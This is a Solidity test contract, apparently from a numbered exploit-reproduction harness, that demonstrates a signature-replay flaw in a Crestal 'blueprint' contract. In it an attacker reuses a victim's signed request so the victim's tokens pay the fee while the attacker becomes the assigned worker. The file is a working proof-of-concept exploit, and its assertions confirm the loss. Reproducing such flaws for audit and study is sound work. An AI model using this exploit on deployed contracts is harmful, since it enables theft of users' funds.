// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L04_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    bytes32 private constant PID = bytes32(uint256(0x123456));
    string private constant PROP = "base64Proposal";
    string private constant URL = "https://app.crestal.network";

    function _sign() internal view returns (bytes memory sig, address signer) {
        uint256 pk = 0xA11CE;
        signer = vm.addr(pk);
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROP, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address signer) internal {
        mockToken.mint(signer, COST * 10);
        vm.prank(signer);
        mockToken.approve(address(blueprint), COST);
    }

    function _attack(address attacker, bytes memory sig) internal returns (bytes32 requestID) {
        vm.prank(attacker);
        requestID = blueprint.createAgentWithTokenWithSig(
            PID, PROP, attacker, URL, address(mockToken), sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address attacker = address(0xB0B);
        (bytes memory sig, address signer) = _sign();

        _measureToken(address(mockToken));
        _setupPayment();
        _fundAndApprove(signer);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(signer);
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        bytes32 requestID = _attack(attacker, sig);

        assertEq(mockToken.balanceOf(signer), victimBefore - COST, "victim did not lose payment");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            feeBefore + COST,
            "fee not collected"
        );

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker not assigned as worker");
    }
}
